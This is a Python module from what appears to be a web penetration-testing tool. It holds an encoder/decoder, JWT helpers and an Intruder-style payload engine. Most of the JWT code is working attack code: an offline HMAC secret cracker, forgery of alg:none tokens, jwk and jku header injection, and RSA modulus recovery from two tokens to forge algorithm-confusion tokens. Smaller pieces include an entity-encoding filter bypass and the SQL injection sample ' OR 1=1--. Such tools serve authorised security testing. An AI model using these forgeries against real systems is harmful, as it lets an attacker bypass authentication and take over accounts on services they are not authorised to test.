"""Offline encode/decode/hash and JWT helpers (Decoder & JWT tabs).

Connects to no external service; everything is computed locally.
"""
from __future__ import annotations

import base64
import binascii
import hashlib
import hmac
import html
import itertools
import json
import re
import subprocess
import sys
import urllib.parse
import uuid
from typing import Any, Optional

from blackwall.htmlread import unescape

# ---------------------------------------------------------------------------
# Decoder — each op takes text and returns text, so layers can be chained.
# ---------------------------------------------------------------------------

def _b64_pad(s: str) -> bytes:
    s2 = s.strip().encode("ascii", "ignore")
    pad = (-len(s2)) % 4
    return s2 + b"=" * pad


def _b64_strict(data: bytes) -> bytes:
    """The Decoder's base64: both alphabets, white space, missing padding and joined padded values are fine. Any other
    character is an error: skipping it would shift the rest and show wrong bytes as a result."""
    text = b"".join(data.split()).translate(bytes.maketrans(b"-_", b"+/"))
    bad = re.search(r"[^A-Za-z0-9+/=]", text.decode("utf-8", "replace"))
    if bad:
        raise ValueError(f"not base64: unexpected character {bad.group(0)!r}")
    out = b""
    for part in re.split(rb"=+", text):
        if len(part) % 4 == 1:
            raise ValueError("not base64: one character too many or too few")
        out += base64.b64decode(part + b"=" * (-len(part) % 4), validate=True)
    return out


DECODER_OPS = {
    "base64-encode",
    "base64-decode",
    "base64url-encode",
    "base64url-decode",
    "url-encode",
    "url-encode-all",
    "url-decode",
    "html-encode",
    "html-dec-entities",
    "html-hex-entities",
    "html-decode",
    "unicode-escape",
    "js-hex-escape",
    "js-unescape",
    "hex-encode",
    "hex-decode",
    "ascii-encode",
    "ascii-decode",
    "md5",
    "sha1",
    "sha256",
    "sha512",
}

_JS_ESC = re.compile(r"\\u\{([0-9A-Fa-f]{1,6})\}|\\u([0-9A-Fa-f]{4})|\\x([0-9A-Fa-f]{2})")


def _js_unescape(text: str) -> str:
    """Decode \\uXXXX, \\u{X...} and \\xHH escapes (surrogate pairs joined)."""
    out = _JS_ESC.sub(lambda m: chr(int(m.group(1) or m.group(2) or m.group(3), 16)), text)
    return out.encode("utf-16", "surrogatepass").decode("utf-16")


# Ops that work on the bytes themselves; the others read their input as UTF-8 text.
# Bytes travel between the steps of a chain, so base64-decode -> hex-encode of "/w==" gives
# "ff" (decoding to text first turned 0xFF into U+FFFD, "efbfbd"). Text is made only to show
# a step's output.
def _apply_bytes(op: str, data: bytes) -> bytes:
    if op == "base64-encode":
        return base64.b64encode(data)
    if op == "base64-decode":
        return _b64_strict(data)
    if op == "base64url-encode":
        return base64.urlsafe_b64encode(data).rstrip(b"=")
    if op == "base64url-decode":
        return _b64_strict(data)
    if op == "url-encode":
        return urllib.parse.quote(data, safe="").encode("ascii")
    if op == "url-decode":
        return urllib.parse.unquote_to_bytes(data)
    if op == "url-encode-all":
        return "".join(f"%{b:02X}" for b in data).encode("ascii")
    if op == "hex-encode":
        return data.hex().encode("ascii")
    if op == "hex-decode":
        cleaned = "".join(data.decode("latin-1").split()).replace("0x", "")
        return bytes.fromhex(cleaned)
    if op in ("md5", "sha1", "sha256", "sha512"):
        return hashlib.new(op, data).hexdigest().encode("ascii")
    return _apply_text(op, data.decode("utf-8", "replace")).encode("utf-8", "surrogatepass")


def _apply_text(op: str, text: str) -> str:
    if op == "html-encode":
        return html.escape(text)
    # Every character as an entity — filter bypass (e.g. SQL keywords inside XML).
    if op == "html-dec-entities":
        return "".join(f"&#{ord(c)};" for c in text)
    if op == "html-hex-entities":
        return "".join(f"&#x{ord(c):x};" for c in text)
    if op == "unicode-escape":   # JavaScript/JSON \\uXXXX for every character (UTF-16 units)
        units = text.encode("utf-16-be")
        return "".join(f"\\u{int.from_bytes(units[i:i + 2], 'big'):04x}" for i in range(0, len(units), 2))
    if op == "js-hex-escape":    # \\xHH for ASCII, \\uXXXX above
        return "".join(f"\\x{ord(c):02x}" if ord(c) < 0x100 else
                       "".join(f"\\u{int.from_bytes(c.encode('utf-16-be')[i:i + 2], 'big'):04x}"
                               for i in range(0, len(c.encode('utf-16-be')), 2)) for c in text)
    if op == "js-unescape":
        return _js_unescape(text)
    if op == "html-decode":
        return unescape(text)
    if op == "ascii-encode":
        return " ".join(str(ord(c)) for c in text)
    if op == "ascii-decode":
        return "".join(chr(int(tok)) for tok in text.split())
    raise ValueError(f"unknown op: {op}")


def _show(data: bytes) -> str:
    return data.decode("utf-8", "replace")


def apply_op(op: str, text: str) -> str:
    return _show(_apply_bytes(op, text.encode("utf-8", "surrogatepass")))


def run_pipeline(text: str, ops: list[str]) -> list[dict]:
    """Return each step's output: [{op, output, error}]."""
    steps: list[dict] = []
    cur = text.encode("utf-8", "surrogatepass")
    for op in ops:
        if op not in DECODER_OPS:
            steps.append({"op": op, "output": None, "error": "unknown op"})
            break
        try:
            cur = _apply_bytes(op, cur)
            steps.append({"op": op, "output": _show(cur), "error": None})
        except (binascii.Error, ValueError, UnicodeError) as exc:
            steps.append({"op": op, "output": None, "error": f"{type(exc).__name__}: {exc}"})
            break
    return steps


# ---------------------------------------------------------------------------
# JWT
# ---------------------------------------------------------------------------

def _b64url_decode(seg: str) -> bytes:
    return base64.urlsafe_b64decode(_b64_pad(seg))


def _b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def _unwrapped(token: str) -> str:
    """The token without white space: one copied from a terminal or a mail holds line breaks."""
    return "".join(token.split())


_JWT_SEGMENT = re.compile(r"[A-Za-z0-9_-]+=*")


def _signed_parts(token: str) -> list[str]:
    """The three segments of a signed JWT. A character that is not base64url is refused: decoding skips it, but the
    signature would then be checked over another text and never match."""
    parts = _unwrapped(token).split(".")
    if len(parts) != 3 or not parts[2]:
        raise ValueError("a signed JWT is needed (header.payload.signature)")
    for name, seg in zip(("header", "payload", "signature"), parts):
        if seg and not _JWT_SEGMENT.fullmatch(seg):
            raise ValueError(f"the token's {name} holds a character that is not base64url")
    return parts


def _int_to_b64url(value: int) -> str:
    """Big-endian, minimal-length base64url of a non-negative integer (JWK n/e)."""
    length = max(1, (value.bit_length() + 7) // 8)
    return _b64url_encode(value.to_bytes(length, "big"))


JWT_CRACK_MAX = 5_000_000
_HMAC_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


def jwt_crack(token: str, candidates, limit: int = JWT_CRACK_MAX) -> dict:
    """Find the HMAC secret of an HS256/384/512 JWT among ``candidates`` (offline).

    Returns {"alg", "secret" (None if not found), "tried"}.
    """
    parts = _signed_parts(token)
    header = json.loads(_b64url_decode(parts[0]))
    alg = str(header.get("alg", "")).upper() if isinstance(header, dict) else ""
    if alg not in _HMAC_ALGS:
        raise ValueError(f"only HMAC tokens (HS256/384/512) can be cracked; this one is {alg or 'unknown'}")
    signing_input = (parts[0] + "." + parts[1]).encode("ascii")
    sig = _b64url_decode(parts[2])
    digest = _HMAC_ALGS[alg]
    tried = 0
    for cand in candidates:
        if tried >= limit:
            break
        tried += 1
        key = cand.encode("utf-8") if isinstance(cand, str) else cand
        if hmac.compare_digest(hmac.new(key, signing_input, digest).digest(), sig):
            return {"alg": alg, "secret": cand if isinstance(cand, str) else cand.decode("latin-1"), "tried": tried}
    return {"alg": alg, "secret": None, "tried": tried}


def _writable(value: Any) -> bool:
    """Can ``value`` be sent as JSON? NaN, 1e999 and half an emoji ("\\ud83d") are parsed, but cannot be written again."""
    try:
        json.dumps(value, allow_nan=False, ensure_ascii=False).encode("utf-8")
    except ValueError:
        return False
    return True


def jwt_decode(token: str) -> dict:
    """Decode a JWT without verification (header/payload/signature). A segment that is not JSON, or JSON that cannot be
    written again (``_writable``), is returned as its text."""
    token = _unwrapped(token)
    parts = token.split(".")
    if len(parts) not in (2, 3):
        raise ValueError("Invalid JWT: expected 2-3 dot-separated segments")

    def _parse(seg: str) -> tuple[Any, Any]:
        """(parsed, shown)"""
        raw = _b64url_decode(seg).decode("utf-8", "replace")
        try:
            value = json.loads(raw)
        except json.JSONDecodeError:
            return raw, raw  # show as raw text
        return value, value if _writable(value) else raw

    header, header_shown = _parse(parts[0])
    _, payload_shown = _parse(parts[1])
    signature_b64 = parts[2].encode("utf-8", "backslashreplace").decode("utf-8") if len(parts) == 3 else ""
    alg = header.get("alg") if isinstance(header, dict) else None
    if not _writable(alg):
        alg = json.dumps(alg)
    return {
        "header": header_shown,
        "payload": payload_shown,
        "signature": signature_b64,
        "alg": alg,
        "parts": len(parts),
    }


def _signing_input(header: dict, payload: Any, payload_text: Optional[str] = None) -> str:
    def text(value: Any) -> str:          # allow_nan=False: "Infinity" / "NaN" would make a token that is not JSON
        return json.dumps(value, separators=(",", ":"), ensure_ascii=False, allow_nan=False)
    if payload_text is not None:
        json.loads(payload_text)
    h = _b64url_encode(text(header).encode("utf-8"))
    p = _b64url_encode((text(payload) if payload_text is None else payload_text).encode("utf-8"))
    return f"{h}.{p}"


def jwt_sign(
    payload: Any,
    *,
    alg: str,
    secret: str = "",
    extra_header: dict | None = None,
    private_key_pem: str = "",
    jku: str = "",
    payload_text: Optional[str] = None,
) -> dict:
    """Produce a new token with alg:none, HS256, or RS256.

    ``payload_text``: the payload as JSON text, signed exactly as given instead of ``payload`` (a repeated key or 1e999
    does not survive parsing).

    RS256 forges a token signed by an RSA-2048 key. Two header-injection variants:
      * default (``jku`` empty): embed the public key in the header as a ``jwk``
        (kty/n/e/kid) — the "jwk header injection" attack.
      * ``jku`` set: put only ``kid`` + ``alg`` + ``jku:<URL>`` in the header (no
        embedded jwk) — the "jku header injection" attack; the matching public key
        is returned as a JWK Set to host at that URL.
    If ``private_key_pem`` is empty a fresh key is generated and returned so the
    same key can be reused across signs; otherwise the given PEM RSA key is used.
    """
    alg = alg.upper()
    # Base it on the user-supplied header (and field order); otherwise a sane default.
    header: dict = dict(extra_header) if extra_header else {"alg": alg, "typ": "JWT"}
    header["alg"] = "none" if alg == "NONE" else alg  # always set alg per the choice

    if alg == "NONE":
        signing_input = _signing_input(header, payload, payload_text)
        # alg:none tokens have an empty signature segment but keep the trailing dot.
        return {"token": f"{signing_input}.", "header": header}

    if alg == "HS256":
        signing_input = _signing_input(header, payload, payload_text)
        sig = hmac.new(secret.encode("utf-8"), signing_input.encode("ascii"), hashlib.sha256).digest()
        return {"token": f"{signing_input}.{_b64url_encode(sig)}", "header": header}

    if alg == "RS256":
        # Lazy import: cryptography is only needed for RSA signing.
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import padding, rsa

        if private_key_pem.strip():
            key = serialization.load_pem_private_key(private_key_pem.encode("utf-8"), password=None)
            if not isinstance(key, rsa.RSAPrivateKey):
                raise ValueError("private_key_pem must be an RSA private key")
        else:
            key = rsa.generate_private_key(public_exponent=65537, key_size=2048)

        numbers = key.public_key().public_numbers()
        kid = str(header.get("kid") or uuid.uuid4())
        jwk = {
            "kty": "RSA",
            "e": _int_to_b64url(numbers.e),
            "kid": kid,
            "n": _int_to_b64url(numbers.n),
        }
        header["kid"] = kid
        if jku.strip():
            # jku header injection: reference the key set by URL, do NOT embed it.
            header.pop("jwk", None)
            header["jku"] = jku.strip()
        else:
            # jwk header injection: embed the attacker-controlled public key.
            header.pop("jku", None)
            header["jwk"] = jwk

        signing_input = _signing_input(header, payload, payload_text)
        sig = key.sign(signing_input.encode("ascii"), padding.PKCS1v15(), hashes.SHA256())
        pem = key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.PKCS8,
            encryption_algorithm=serialization.NoEncryption(),
        ).decode("ascii")
        return {
            "token": f"{signing_input}.{_b64url_encode(sig)}",
            "header": header,
            "jwk": jwk,
            "jwks": {"keys": [jwk]},   # host this at the jku URL for jku injection
            "private_key": pem,
        }

    raise ValueError(f"unsupported alg: {alg} (none, HS256, or RS256)")


def jwk_to_pem(data: Any) -> dict:
    """Convert an RSA public JWK (or a JWK Set) to a PEM SubjectPublicKeyInfo key.

    For the "algorithm confusion" attack: fetch the server's RSA public key as a
    JWK, convert it here to PEM, then HS256-sign a token with that exact PEM text
    as the HMAC key. Accepts a single JWK (``{"kty":"RSA","n":..,"e":..}``) or a
    JWK Set (``{"keys":[...]}``); the first RSA key is used. n/e are base64url.
    """
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa

    if isinstance(data, str):
        data = json.loads(data)
    if not isinstance(data, dict):
        raise ValueError("expected a JWK or JWK Set object")

    jwk = data
    if "keys" in data:
        rsa_keys = [k for k in (data.get("keys") or []) if isinstance(k, dict) and k.get("kty") == "RSA"]
        if not rsa_keys:
            raise ValueError("no RSA key found in the JWK Set")
        jwk = rsa_keys[0]

    if jwk.get("kty") != "RSA":
        raise ValueError("JWK kty must be RSA")
    if not jwk.get("n") or not jwk.get("e"):
        raise ValueError("JWK is missing the n/e parameters")

    n = int.from_bytes(_b64url_decode(jwk["n"]), "big")
    e = int.from_bytes(_b64url_decode(jwk["e"]), "big")
    public_key = rsa.RSAPublicNumbers(e, n).public_key()
    pem = public_key.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    ).decode("ascii")
    return {"pem": pem, "kid": jwk.get("kid", "")}


# ASN.1 DigestInfo prefixes for EMSA-PKCS1-v1_5 (RFC 8017).
_PKCS1_DIGESTINFO = {
    "sha256": bytes.fromhex("3031300d060960864801650304020105000420"),
    "sha384": bytes.fromhex("3041300d060960864801650304020205000430"),
    "sha512": bytes.fromhex("3051300d060960864801650304020305000440"),
}
_ALG_HASH = {
    "RS256": "sha256", "RS384": "sha384", "RS512": "sha512",
    "PS256": "sha256", "PS384": "sha384", "PS512": "sha512",
}


def _emsa_pkcs1_v15(signing_input: str, em_len: int, hash_name: str) -> bytes:
    """EMSA-PKCS1-v1_5 encode: 00 01 FF..FF 00 || DigestInfo || H(signing_input).

    One wrong byte makes the recovered gcd garbage, so this must be exact.
    """
    digest = hashlib.new(hash_name, signing_input.encode("ascii")).digest()
    t = _PKCS1_DIGESTINFO[hash_name] + digest
    ps_len = em_len - len(t) - 3
    if ps_len < 8:
        raise ValueError("signature too short for PKCS#1 v1.5 padding")
    return b"\x00\x01" + b"\xff" * ps_len + b"\x00" + t


def _token_sig_and_message(token: str) -> "tuple[int, int, int]":
    """From a signed JWT return (s, m, k): signature int, PKCS#1 message int, byte length."""
    parts = _signed_parts(token)
    try:
        header = json.loads(_b64url_decode(parts[0]))
    except Exception:
        raise ValueError("cannot parse the JWT header")
    alg = str((header or {}).get("alg", "RS256")).upper()
    hash_name = _ALG_HASH.get(alg, "sha256")  # assume SHA-256 (RS256) if unknown
    sig = _b64url_decode(parts[2])
    signing_input = f"{parts[0]}.{parts[1]}"
    s = int.from_bytes(sig, "big")
    m = int.from_bytes(_emsa_pkcs1_v15(signing_input, len(sig), hash_name), "big")
    return s, m, len(sig)


def recover_rsa_modulus(
    token1: str,
    token2: str,
    *,
    payload: Any = None,
    extra_header: dict | None = None,
    e: int = 65537,
    payload_text: Optional[str] = None,
) -> dict:
    """Recover the server's RSA public key from TWO RS256 JWTs (the "sig2n" trick).

    For a signature s over message m (PKCS#1 v1.5 of the hashed signing input),
    verification is s**e == m (mod n), so n divides s**e - m. Therefore
    gcd(s1**e - m1, s2**e - m2) is a multiple of n; dividing out small factors and
    verifying each divisor against both signatures recovers n. For each candidate
    an X.509 (SubjectPublicKeyInfo) PEM is returned, plus a demo HS256 token signed
    with that PEM as the HMAC key (algorithm confusion) using the given payload.

    Requires gmpy2 (GMP) — the s**e values are ~16 MB integers and a subquadratic
    gcd is needed to finish in seconds rather than hours.
    """
    try:
        import gmpy2
    except ImportError:
        raise ValueError(
            "modulus recovery needs gmpy2 (pure-Python gcd on these integers is "
            "infeasible). Install it with: pip install gmpy2"
        )

    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa

    s1, m1, k1 = _token_sig_and_message(token1)
    s2, m2, k2 = _token_sig_and_message(token2)
    if k1 != k2:
        raise ValueError("the two tokens have different signature lengths (different keys?)")
    if s1 == s2:
        raise ValueError("the two tokens are identical; use two different JWTs from the same server")
    em_len = k1

    # Try the common public exponent first; fall back to 3 only if it finds nothing.
    exps = [e] if e != 65537 else [65537, 3]
    for exp in exps:
        g = int(gmpy2.gcd(gmpy2.mpz(s1) ** exp - m1, gmpy2.mpz(s2) ** exp - m2))
        candidates: list[int] = []
        seen: set[int] = set()
        for factor in range(1, 1001):
            if g % factor:
                continue
            cand = g // factor
            if cand <= 3 or cand % 2 == 0 or cand in seen:
                continue
            # A real k-byte RSA modulus has its top byte set.
            if not (8 * (em_len - 1) < cand.bit_length() <= 8 * em_len):
                continue
            # Authoritative check: both signatures must verify under this modulus.
            if pow(s1, exp, cand) != m1 % cand or pow(s2, exp, cand) != m2 % cand:
                continue
            seen.add(cand)
            candidates.append(cand)

        if candidates:
            results = []
            for n in candidates:
                pem = rsa.RSAPublicNumbers(exp, n).public_key().public_bytes(
                    encoding=serialization.Encoding.PEM,
                    format=serialization.PublicFormat.SubjectPublicKeyInfo,
                ).decode("ascii")
                test_token = jwt_sign(
                    payload if payload is not None else {},
                    alg="HS256",
                    secret=pem,
                    extra_header=extra_header,
                    payload_text=payload_text,
                )["token"]
                results.append({
                    "n_hex": format(n, "x"),
                    "bits": n.bit_length(),
                    "e": exp,
                    "pem": pem,
                    "test_token": test_token,
                })
            return {"e": exp, "count": len(results), "candidates": results}

    return {"e": e, "count": 0, "candidates": []}


RECOVER_TIMEOUT = 180.0      # seconds; two 2048-bit tokens need about 20
_RECOVER_SRC = """
import json, sys
q = json.load(sys.stdin)
sys.path[:] = q["path"]
from blackwall import tools
try:
    out = {"ok": tools.recover_rsa_modulus(q["token1"], q["token2"], **q["options"])}
except ValueError as exc:
    out = {"error": str(exc)}
json.dump(out, sys.stdout)
"""


def recover_rsa_modulus_apart(token1: str, token2: str, **options) -> dict:
    """``recover_rsa_modulus`` in a process of its own: gmpy2 holds the GIL while it computes, and in the engine's process
    every request, approval and running job would stand still for that time."""
    # -I: nothing is imported from the current directory; the child gets this process's import path
    ask = json.dumps({"path": sys.path, "token1": token1, "token2": token2, "options": options})
    try:
        r = subprocess.run([sys.executable, "-I", "-c", _RECOVER_SRC], input=ask.encode("ascii"),
                           capture_output=True, timeout=RECOVER_TIMEOUT)
    except subprocess.TimeoutExpired:
        raise ValueError(f"no result after {RECOVER_TIMEOUT:g} seconds; stopped")
    try:
        out = json.loads(r.stdout)
    except ValueError:
        raise ValueError(f"the calculation stopped with status {r.returncode}: "
                         + r.stderr.decode("utf-8", "replace").strip()[-300:])
    if "error" in out:
        raise ValueError(out["error"])
    return out["ok"]


# ---------------------------------------------------------------------------
# Intruder — substitute payloads into §...§ marked positions
# ---------------------------------------------------------------------------

_MARKER_RE = re.compile(r"§([^§]*)§")


def parse_positions(text: str) -> tuple[list[str], list[str]]:
    """Split the raw request at §...§ markers.

    Returns:
      segments: n+1 plain-text pieces
      defaults: n values, the default inside each marker
    Reassembled with build_request(segments, values).
    """
    segments: list[str] = []
    defaults: list[str] = []
    last = 0
    for m in _MARKER_RE.finditer(text):
        segments.append(text[last : m.start()])
        defaults.append(m.group(1))
        last = m.end()
    segments.append(text[last:])
    return segments, defaults


def build_request(segments: list[str], values: list[str]) -> str:
    """Join segments (n+1) and values (n) into a concrete request."""
    out = [segments[0]]
    for i, val in enumerate(values):
        out.append(val)
        out.append(segments[i + 1])
    return "".join(out)


def build_cases(
    attack: str, defaults: list[str], payload_sets: list[list[str]], max_cases: int = 10_000
) -> list[list[str]]:
    """Produce the per-request position values (length = position count) per attack type."""
    n = len(defaults)
    if n == 0:
        raise ValueError("No §...§ marked position in the request")

    if attack == "sniper":
        if not payload_sets or not payload_sets[0]:
            raise ValueError("sniper requires one payload list")
        lst = payload_sets[0]
        if n * len(lst) > max_cases:       # count BEFORE building: positions x values can be huge
            raise ValueError(f"sniper would produce {n * len(lst)} requests, limit {max_cases}")
        cases: list[list[str]] = []
        for pos in range(n):
            for p in lst:
                values = list(defaults)
                values[pos] = p
                cases.append(values)
        return cases

    if attack == "battering":
        # Battering ram: the same payload goes into every position at once.
        if not payload_sets or not payload_sets[0]:
            raise ValueError("battering ram requires one payload list")
        return [[p] * n for p in payload_sets[0]]

    if attack == "pitchfork":
        if len(payload_sets) < n:
            raise ValueError(f"pitchfork requires {n} lists (one per position)")
        k = min(len(payload_sets[i]) for i in range(n))
        rows = [[payload_sets[i][j] for i in range(n)] for j in range(k)]
        return [row for row in rows if None not in row]       # None: skipped by a rule, the whole pair goes

    if attack == "cluster":
        if len(payload_sets) < n:
            raise ValueError(f"cluster bomb requires {n} lists (one per position)")
        lists = [payload_sets[i] for i in range(n)]
        if any(len(x) == 0 for x in lists):
            raise ValueError("cluster bomb requires each list to have at least one payload")
        total = 1
        for x in lists:
            total *= len(x)
        if total > max_cases:
            raise ValueError(f"cluster bomb would produce {total} requests, limit {max_cases}")
        return [list(combo) for combo in itertools.product(*lists)]

    raise ValueError(f"unknown attack type: {attack}")


# Whitespace around a header name or value: ASCII only. str.strip() without arguments also removes the characters that
# stand for the bytes 0x85 and 0xA0, so a value ending in a UTF-8 "à" (C3 A0) would lose its last byte.
HTTP_WS = " \t\r\n\v\f"


def host_header(headers: list[tuple[str, str]]) -> str:
    for k, v in headers:
        if k.lower() == "host":
            return v
    return ""


# METHOD target [HTTP/x]: the target is everything between the method and one trailing version, spaces included.
_REQUEST_LINE_RE = re.compile(r"(\S+)\s+(.+?)(?:[ \t]HTTP/\S*)?", re.IGNORECASE | re.DOTALL)


def tidy_request_line(text: str) -> str:
    """Single spaces in a plain ``METHOD target HTTP/x`` line typed with more. Not for Intruder, where a space
    before the version may be the end of a payload."""
    line, nl, rest = text.replace("\r\n", "\n").lstrip("\n").partition("\n")
    parts = line.split()
    return (" ".join(parts) if len(parts) == 3 else line) + nl + rest


def parse_request(text: str) -> tuple[str, str, list[tuple[str, str]], bytes]:
    """Split a raw request into method, path (request-line target), headers, body.

    Does NOT resolve the URL — the connection target (scheme/host/port) is supplied
    separately, so it does not depend on the Host: line (same target logic as Repeater).

    Whitespace and control characters inside the target (an Intruder payload ``' OR 1=1--``) come back
    percent-encoded, as ``httpsend.raw_target`` sends them: every caller, HTTP/2 included, gets the whole target.
    """
    text = text.replace("\r\n", "\n")
    # Strip leading blank lines (paste artifact) — the first real line is the request line.
    text = text.lstrip("\n")
    head, _, body = text.partition("\n\n")
    lines = head.split("\n")
    if not lines or not lines[0].strip():
        raise ValueError("empty request line")
    # The request line must contain AT LEAST method + path (METHOD /path [HTTP/x]).
    # A single-token line (e.g. a body line "search=x") is NOT a request line → do not
    # write the body into method; raise a clear error.
    m = _REQUEST_LINE_RE.fullmatch(lines[0].strip())
    if m is None:
        raise ValueError(
            f"invalid request line: expected 'METHOD /path [HTTP/x]', "
            f"got: {lines[0]!r} (the first line must be the request line)"
        )
    method = m.group(1)
    path = re.sub(r"[\x00-\x20\x7f]", lambda c: f"%{ord(c.group()):02X}", m.group(2))

    headers: list[tuple[str, str]] = []
    for ln in lines[1:]:
        if not ln.strip() or ":" not in ln:
            continue
        k, v = ln.split(":", 1)
        headers.append((k.strip(HTTP_WS), v.strip(HTTP_WS)))
    return method, path, headers, body.encode("utf-8")


def decode_base64(text: str) -> bytes:
    """Base64 whose bytes will be sent. Spaces and line breaks (a pasted, wrapped text) are fine; any other foreign
    character is a ValueError, where ``b64decode`` alone drops it and decodes something else."""
    return base64.b64decode(re.sub(r"[ \t\r\n]+", "", text), validate=True)


def clean_host(host: str, port: Optional[int] = None) -> tuple[str, Optional[int]]:
    """Strip scheme/path/whitespace/embedded port from host → (host, port). A non-ASCII name comes back in its
    canonical IDNA spelling (``config.canon_host``: what the scope checks and the resolver dials), unchanged when
    it has none (the scope then refuses it)."""
    host = (host or "").strip()
    if "://" in host:                      # drop the scheme prefix
        host = host.split("://", 1)[1]
    host = host.split("/", 1)[0].strip()   # drop path and whitespace
    host = host.split("?", 1)[0].strip()
    # embedded port ("host:port", "[IPv6]:port"; a bare IPv6 literal has none)
    v6, bracket, tail = host.partition("]")
    if (bracket and tail.startswith(":")) if host.startswith("[") else host.count(":") == 1:
        h, _, p = (v6 + bracket, ":", tail[1:]) if bracket else host.partition(":")
        host = h.strip()
        if not port:
            try:
                port = int(p)
            except ValueError:
                pass
    if not host.isascii():
        from blackwall import config
        host = config.canon_host(host) or host
    return host, port


def resolve_url(scheme: str, host: str, port: Optional[int], path: str) -> str:
    """Safely build the connection target from scheme+host+port+path.

    Strips any accidental scheme/path/whitespace/port inside host.
    """
    scheme = (scheme or "").strip().lower()
    if scheme not in ("http", "https"):
        scheme = "http"

    host, port = clean_host(host, port)

    if not host:
        raise ValueError("could not resolve target host")
    if not port:
        port = 443 if scheme == "https" else 80

    # if the request-line is an absolute URL, use it as-is
    if path.startswith(("http://", "https://")):
        return path
    if not path.startswith("/"):
        path = "/" + path

    default_port = (scheme == "https" and port == 443) or (scheme == "http" and port == 80)
    if ":" in host and not host.startswith("["):      # IPv6 literal
        host = f"[{host}]"
    netloc = host if default_port else f"{host}:{port}"
    return f"{scheme}://{netloc}{path}"
